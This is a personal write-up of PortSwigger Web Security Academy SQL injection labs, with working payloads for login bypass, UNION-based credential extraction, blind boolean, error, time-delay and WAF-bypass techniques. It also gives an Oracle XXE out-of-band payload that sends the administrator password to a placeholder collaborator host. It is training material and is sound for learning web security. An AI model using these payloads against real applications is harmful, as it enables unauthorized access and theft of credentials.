# SQL Injection — PortSwigger Lab Writeups

**Author:** Yagnesh Poojary  
**Platform:** PortSwigger Web Security Academy  
**Profile:** [TryHackMe](https://tryhackme.com/p/Ryuk77) | [LinkedIn](https://www.linkedin.com/in/yagnesh-poojary-7b7a161a8)

> Personal lab writeups documenting hands-on SQL injection testing across all major attack categories. Each writeup covers the vulnerability concept, my testing approach, payloads used, and key takeaways.

---

## Table of Contents

1. [What is SQL Injection?](#what-is-sql-injection)
2. [Lab 1 — Hidden Data Retrieval via WHERE Clause](#lab-1--hidden-data-retrieval-via-where-clause)
3. [Lab 2 — Login Bypass via Application Logic Subversion](#lab-2--login-bypass-via-application-logic-subversion)
4. [Lab 3 — UNION Attack: Determining Number of Columns](#lab-3--union-attack-determining-number-of-columns)
5. [Lab 4 — UNION Attack: Finding a Column Containing Text](#lab-4--union-attack-finding-a-column-containing-text)
6. [Lab 5 — UNION Attack: Retrieving Data from Other Tables](#lab-5--union-attack-retrieving-data-from-other-tables)
7. [Lab 6 — UNION Attack: Retrieving Multiple Values in a Single Column](#lab-6--union-attack-retrieving-multiple-values-in-a-single-column)
8. [Lab 7 — Querying Database Type and Version (MySQL/Microsoft)](#lab-7--querying-database-type-and-version-mysqlmicrosoft)
9. [Lab 8 — Listing Database Contents (Non-Oracle)](#lab-8--listing-database-contents-non-oracle)
10. [Lab 9 — Blind SQLi: Conditional Responses](#lab-9--blind-sqli-conditional-responses)
11. [Lab 10 — Blind SQLi: Conditional Errors](#lab-10--blind-sqli-conditional-errors)
12. [Lab 11 — Visible Error-Based SQLi](#lab-11--visible-error-based-sqli)
13. [Lab 12 — Blind SQLi: Time Delays with Data Retrieval](#lab-12--blind-sqli-time-delays-with-data-retrieval)
14. [Lab 13 — Blind SQLi: Out-of-Band (OAST) Interaction](#lab-13--blind-sqli-out-of-band-oast-interaction)
15. [Lab 14 — Blind SQLi: Out-of-Band Data Exfiltration](#lab-14--blind-sqli-out-of-band-data-exfiltration)
16. [Lab 15 — Filter Bypass via XML Encoding](#lab-15--filter-bypass-via-xml-encoding)
17. [Second-Order SQL Injection](#second-order-sql-injection)
18. [Key Takeaways](#key-takeaways)

---

## What is SQL Injection?

SQL Injection (SQLi) is a web security vulnerability that allows an attacker to interfere with the queries an application makes to its database. A successful attack can result in:

- Unauthorized access to sensitive data (passwords, PII, financial records)
- Modification or deletion of data
- Authentication bypass
- Server compromise and persistent backdoors
- Denial-of-service attacks

**Detection methods:**
- Submit a single quote `'` and look for errors or anomalies
- Test boolean conditions: `OR 1=1` vs `OR 1=2`
- Inject time-delay payloads and measure response time
- Use OAST payloads (Burp Collaborator / Interactsh) to detect out-of-band interactions

---

## Lab 1 — Hidden Data Retrieval via WHERE Clause

**Difficulty:** Apprentice  
**Vulnerability:** SQL injection in product category filter

### Concept
The application constructs this query:
```sql
SELECT * FROM products WHERE category = 'Gifts' AND released = 1
```
The `released = 1` condition hides unreleased products. By injecting a comment sequence, we remove that filter entirely.

### Approach
Intercepted the category filter request in Burp Suite and modified the `category` parameter.

### Payload
```
/filter?category=Gifts'+OR+1=1--
```

Resulting query:
```sql
SELECT * FROM products WHERE category = 'Gifts' OR 1=1--' AND released = 1
```

### Result
`OR 1=1` is always true, returning all products including unreleased ones. The `--` comments out the `AND released = 1` restriction entirely.

### Fix
Use parameterized queries (prepared statements) so user input is never interpreted as SQL syntax.

---

## Lab 2 — Login Bypass via Application Logic Subversion

**Difficulty:** Apprentice  
**Vulnerability:** SQL injection in login function

### Concept
Login query:
```sql
SELECT * FROM users WHERE username = 'INPUT' AND password = 'INPUT'
```
By injecting a comment sequence into the username, the password check is removed entirely.

### Payload
```
Username: administrator'--
Password: (blank)
```

Resulting query:
```sql
SELECT * FROM users WHERE username = 'administrator'--' AND password = ''
```

### Result
The `--` comments out the `AND password = ''` clause. The application logs in as administrator with no password required.

### Key Observation
After intercepting the POST request in Burp Suite, I received a `302` redirect response with a session cookie. Using the `Location: /my-account?id=administrator` header confirmed successful login as administrator.

---

## Lab 3 — UNION Attack: Determining Number of Columns

**Difficulty:** Apprentice  
**Vulnerability:** SQL injection in product category filter

### Concept
Before a UNION attack can retrieve data from other tables, we must know exactly how many columns the original query returns. Two methods work here: `ORDER BY` incrementing, or adding NULL values to a UNION SELECT.

### Method 1 — ORDER BY
```
/filter?category=Gifts'+ORDER+BY+1--   → 200 OK
/filter?category=Gifts'+ORDER+BY+2--   → 200 OK
/filter?category=Gifts'+ORDER+BY+3--   → 200 OK
/filter?category=Gifts'+ORDER+BY+4--   → Error (column doesn't exist)
```
Result: **3 columns**

### Method 2 — NULL Values
```
'+UNION+SELECT+NULL--           → Error
'+UNION+SELECT+NULL,NULL--      → Error
'+UNION+SELECT+NULL,NULL,NULL-- → 200 OK ✅
```

### Key Notes
- Oracle databases require `FROM DUAL`: `'+UNION+SELECT+NULL,NULL,NULL+FROM+DUAL--`
- MySQL requires a space after `--`: use `-- ` or `#` instead
- A hidden column (e.g. a row number) may exist even if not visually displayed on the page

---

## Lab 4 — UNION Attack: Finding a Column Containing Text

**Difficulty:** Apprentice  
**Vulnerability:** SQL injection in product category filter

### Concept
After finding the number of columns (3 in this case), we need to identify which column accepts string data — not all columns may be compatible with `VARCHAR`.

### Approach
Tested each column position by placing a string value (`'a'`) and substituting `NULL` in others:

```
'+UNION+SELECT+'a',NULL,NULL--   → Error (col 1 not string-compatible)
'+UNION+SELECT+NULL,'a',NULL--   → 200 OK ✅ (col 2 accepts strings)
'+UNION+SELECT+NULL,NULL,'a'--   → Error
```

The lab provided a random value (`Zti63J`) to confirm which column reflects output on screen.

### Payload Used
```
GET /filter?category=Pets'+UNION+SELECT+NULL,'Zti63J',NULL--
```

### Result
The string `Zti63J` appeared in the response, confirming column 2 is string-compatible. Lab solved.

---

## Lab 5 — UNION Attack: Retrieving Data from Other Tables

**Difficulty:** Apprentice  
**Vulnerability:** SQL injection in product category filter

### Concept
With column count and string-compatible columns identified, we can now pull data directly from other tables — in this case, the `users` table containing `username` and `password`.

### Steps
1. Confirmed 2 columns, both string-compatible:
```
'+UNION+SELECT+'abc','def'--
```
2. Retrieved all credentials from the `users` table:
```
'+UNION+SELECT+username,+password+FROM+users--
```

### Result
The response returned all usernames and passwords. Used the `administrator` credentials to log in and solve the lab.

### Why This Works
The UNION appends the result of our injected SELECT to the original query's output. Since both queries return 2 string-compatible columns, the database combines them cleanly.

---

## Lab 6 — UNION Attack: Retrieving Multiple Values in a Single Column

**Difficulty:** Apprentice  
**Vulnerability:** SQL injection in product category filter

### Concept
When only one column is string-compatible, we can't retrieve two separate fields (username + password) individually. The solution is **string concatenation** — merging both values into a single column output using a separator.

### Confirming Single String-Compatible Column
```
'+UNION+SELECT+NULL,'abc'--  → 200 OK ✅
'+UNION+SELECT+'abc',NULL--  → Error
```

### Payload — String Concatenation
```
'+UNION+SELECT+NULL,username||'~'||password+FROM+users--
```

The `||` operator concatenates strings in Oracle/PostgreSQL. The `~` acts as a delimiter to split username and password in the output.

### Result
Response contained entries like:
```
administrator~s3cure
wiener~peter
```

### Database-Specific Concatenation Syntax
| Database | Syntax |
|---|---|
| Oracle / PostgreSQL | `'a'||'b'` |
| MySQL / MSSQL | `'a'+'b'` or `CONCAT('a','b')` |

---

## Lab 7 — Querying Database Type and Version (MySQL/Microsoft)

**Difficulty:** Apprentice

### Version Query Payloads by Database
| Database | Query |
|---|---|
| MySQL / MSSQL | `SELECT @@version` |
| Oracle | `SELECT * FROM v$version` |
| PostgreSQL | `SELECT version()` |

### Payload Used
```
'+UNION+SELECT+'abc','def'#
'+UNION+SELECT+@@version,+NULL#
```

Note: MySQL requires `#` for comments instead of `--` (or `-- ` with a trailing space).

### Result
The database version string was returned in the response, identifying the DBMS as MySQL/Microsoft SQL Server.

---

## Lab 8 — Listing Database Contents (Non-Oracle)

**Difficulty:** Practitioner  
**Vulnerability:** SQL injection in product category filter

### Concept
When table/column names are unknown, we query the `information_schema` — a built-in metadata schema available in MySQL, PostgreSQL, and MSSQL (not Oracle).

### Steps

**Step 1 — List all tables:**
```
'+UNION+SELECT+table_name,+NULL+FROM+information_schema.tables--
```
Found target table: `users_urgpap`

**Step 2 — List columns in that table:**
```
'+UNION+SELECT+column_name,+NULL+FROM+information_schema.columns+WHERE+table_name='users_urgpap'--
```
Found: `username_qsjopt`, `password_idhdey`

**Step 3 — Extract credentials:**
```
'+UNION+SELECT+username_qsjopt,+password_idhdey+FROM+users_urgpap--
```

### Result
Recovered administrator credentials and logged in to solve the lab.

---

## Lab 9 — Blind SQLi: Conditional Responses

**Difficulty:** Practitioner  
**Vulnerability:** Blind SQL injection via tracking cookie

### Concept
The application does not return query results in the response. However, it displays a `Welcome back` message when the tracking cookie query returns rows. We exploit this boolean difference to extract data character by character.

### Step 1 — Confirm Vulnerability
```
TrackingId=xyz' AND '1'='1   → Welcome back ✅ (true condition)
TrackingId=xyz' AND '1'='2   → No Welcome back ✅ (false condition)
```

### Step 2 — Confirm `users` Table Exists
```
TrackingId=xyz' AND (SELECT 'x' FROM users LIMIT 1)='x'--
```
→ `Welcome back` confirmed the `users` table exists.

### Step 3 — Confirm `administrator` User Exists
```
TrackingId=xyz' AND (SELECT username FROM users WHERE username='administrator')='administrator'--
```
→ `Welcome back` confirmed administrator exists.

### Step 4 — Determine Password Length
```
TrackingId=xyz' AND (SELECT username FROM users WHERE username='administrator' AND LENGTH(password)>1)='administrator'--
```
Used Burp Intruder to brute-force numbers 1–50. The `Welcome back` message disappeared after position 20, confirming **password length = 20 characters**.

### Step 5 — Extract Password Character by Character
Used `SUBSTRING(password, position, 1)` with Burp Intruder Cluster Bomb attack:
```
TrackingId=xyz' AND (SELECT SUBSTRING(password,§1§,1) FROM users WHERE username='administrator')='§a§'--
```
- Payload 1: Numbers 1–20 (character position)
- Payload 2: Brute Forcer a–z, 0–9 (character value)

Filtered results by responses containing `Welcome back` to map each character.

**Recovered password:** `xh1mhkpymali4c0j6uvf`

---

## Lab 10 — Blind SQLi: Conditional Errors

**Difficulty:** Practitioner  
**Vulnerability:** Blind SQL injection via tracking cookie (Oracle database)

### Concept
The application doesn't change its response based on query results — but it does return an error page when SQL errors occur. We trigger divide-by-zero errors conditionally to infer true/false.

### Core Technique — CASE + Division by Zero
```sql
CASE WHEN (condition) THEN 1/0 ELSE 'a' END
```
- If condition is **true** → `1/0` causes a 500 error
- If condition is **false** → `'a'` returns normally

### Key Payloads (Oracle)
```
TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>10 THEN 'A' ELSE 'B' END FROM users WHERE username='administrator')--
```

Used Cluster Bomb attack in Intruder to brute-force password length, then individual characters — similar approach to Lab 9 but using error response (500 vs 200) as the signal instead of `Welcome back`.

### Key Lesson
Different blind SQLi labs use different signals. Always identify your "oracle" first:
- Lab 9: presence/absence of a string in the body
- Lab 10: HTTP 200 vs HTTP 500

---

## Lab 11 — Visible Error-Based SQLi

**Difficulty:** Practitioner  
**Vulnerability:** SQL injection via tracking cookie

### Concept
When databases are misconfigured, verbose error messages can leak query data. By forcing a **type conversion error** using `CAST()`, the database includes the actual data value in the error message — turning blind SQLi into visible SQLi.

### Steps

1. Confirmed injection point with `'` → verbose error revealing full query
2. Commented out broken syntax: `TrackingId=xyz'--`
3. Tested with CAST: `TrackingId=xyz' AND 1=CAST((SELECT 1) AS int)--`
4. Retrieved username from users table:
```
TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--
```
Error response: `ERROR: invalid input syntax for type integer: "administrator"`

5. Retrieved password:
```
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--
```
Password appeared directly in the error message.

### Why CAST Works
`CAST(string AS int)` fails when the string isn't numeric — and PostgreSQL includes the actual string value in the error output. One query extracts the full password without needing character-by-character brute force.

---

## Lab 12 — Blind SQLi: Time Delays with Data Retrieval

**Difficulty:** Practitioner  
**Vulnerability:** Blind SQL injection via tracking cookie

### Concept
The application suppresses all output and errors. The only observable difference is **response time**. We use `pg_sleep()` (PostgreSQL) to introduce conditional delays.

### Step 1 — Identify Database & Confirm Vulnerability
```
TrackingId='||pg_sleep(5)--
```
Response delayed ~5 seconds → confirmed **PostgreSQL**

### Time-Delay Functions by Database
| Database | Function |
|---|---|
| PostgreSQL | `pg_sleep(5)` |
| MySQL | `SLEEP(5)` |
| MSSQL | `WAITFOR DELAY '0:0:5'` |
| Oracle | `DBMS_LOCK.SLEEP(5)` |

### Step 2 — Extract Password Length
```
TrackingId='||(SELECT CASE WHEN (LENGTH(password)=20) THEN pg_sleep(5) ELSE NULL END FROM users WHERE username='administrator')--
```
Confirmed **password = 20 characters**.

### Step 3 — Extract Password Character by Character
```
TrackingId='||(SELECT CASE WHEN (SUBSTR(password,1,1)='a') THEN pg_sleep(5) ELSE NULL END FROM users WHERE username='administrator')--
```

Used Burp Intruder Cluster Bomb. Filtered results by response time ≥ 5000ms to identify each correct character.

### Key Lesson
Time-based SQLi is the most reliable technique when all other signals (errors, body differences) are suppressed. It works because SQL queries are synchronous — a delayed query means a delayed HTTP response.

---

## Lab 13 — Blind SQLi: Out-of-Band (OAST) Interaction

**Difficulty:** Practitioner  
**Vulnerability:** Async SQL injection via tracking cookie

### Concept
When the application runs the SQL query **asynchronously**, response time can't be used. Out-of-band techniques trigger **external DNS/HTTP requests** from the database server to a controlled endpoint (Burp Collaborator / Interactsh).

### Payload Used (Oracle — XXE via EXTRACTVALUE)
```
'+||+(SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f>
<!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//YOUR-COLLABORATOR-ID.oastify.com/">
+%25remote%3b]>'),'/l')+FROM+dual)--
```

### Why This Works
- Oracle's `xmltype()` processes XML documents
- The `<!ENTITY % remote SYSTEM "http://...">` directive forces Oracle to make a DNS request to resolve the external URL
- Burp Collaborator receives and logs the DNS/HTTP callback
- URL encoding (`%3f`, `%3d`) bypasses application-level filtering

### Result
DNS interaction confirmed in Burp Collaborator, confirming blind OAST SQLi on an Oracle database.

---

## Lab 14 — Blind SQLi: Out-of-Band Data Exfiltration

**Difficulty:** Practitioner  
**Vulnerability:** Async SQL injection via tracking cookie (Oracle)

### Concept
Extends Lab 13 — instead of just confirming the callback, we **embed stolen data in the DNS subdomain** of the outbound request. The data appears in the Collaborator log as part of the URL.

### Payload
```
'+||+(SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f>
<!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+
"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||
'.YOUR-COLLABORATOR-ID.oastify.com/">+%25remote%3b]>'),'/l')+FROM+dual)--
```

### How It Works
The password is concatenated into the subdomain portion of the Collaborator URL:
```
http://[STOLEN-PASSWORD].your-collaborator-id.oastify.com/
```

Burp Collaborator receives the DNS request and the password appears directly in the logged URL.

### Result
200 OK received + DNS callback in Collaborator containing the administrator password in the subdomain.

---

## Lab 15 — Filter Bypass via XML Encoding

**Difficulty:** Practitioner  
**Vulnerability:** SQL injection in stock check feature (XML input)

### Concept
The application accepts input via XML in a POST request. A WAF blocks standard SQL injection keywords. By encoding the payload using **XML hex entities**, we bypass the WAF — the server decodes the entities before passing input to the SQL interpreter.

### WAF Bypass Technique
Standard UNION payload gets blocked:
```xml
<storeId>1 UNION SELECT NULL</storeId>
```

Encoded with Hackvertor (hex_entities):
```xml
<storeId><@hex_entities>1 UNION SELECT username || '~' || password FROM users<@/hex_entities></storeId>
```

The WAF sees encoded characters and doesn't recognize the SQL keywords. The server decodes them before SQL execution.

### Result
Usernames and passwords returned in the response, separated by `~`. Used administrator credentials to log in.

### Key Lesson
SQL injection isn't limited to URL parameters. Any user-controlled input processed by the database is a potential injection point — including JSON bodies, XML payloads, HTTP headers, and cookies.

---

## Second-Order SQL Injection

### Concept
**First-order SQLi:** Input is injected and immediately executed in the same request.  
**Second-order SQLi (Stored):** Malicious input is safely stored in the database on first request, then unsafely retrieved and executed in a later, different request.

### Why It's Dangerous
Developers often sanitize input at the point of storage, assuming stored data is safe. When that data is later retrieved and inserted into a query without re-sanitization, the dormant payload executes.

### Example Flow
1. Register with username: `admin'--`
2. Application safely stores this string in the database
3. Later, a password-change function builds a query using the stored username:
```sql
SELECT * FROM users WHERE username = 'admin'--' AND password = '...'
```
4. The `--` comments out the password check, granting unauthorized access

---

## Key Takeaways

| Technique | When to Use | Signal |
|---|---|---|
| Error-based | App returns errors | Error message content |
| UNION-based | Results returned in response | Visible data in response |
| Boolean blind | App behaves differently | Body/status difference |
| Time-based | All other signals suppressed | Response delay |
| OAST | Async query execution | DNS/HTTP callback |
| XML encoding | WAF blocks keywords | Normal response after encoding |

**Testing sequence for any new SQLi target:**
1. Confirm injection with `'` and `--`
2. Identify database type (error messages, version queries)
3. Determine column count (ORDER BY / NULL method)
4. Identify string-compatible columns
5. Choose extraction technique based on what the app reveals

---

*Writeups based on hands-on lab completion at [PortSwigger Web Security Academy](https://portswigger.net/web-security/sql-injection)*
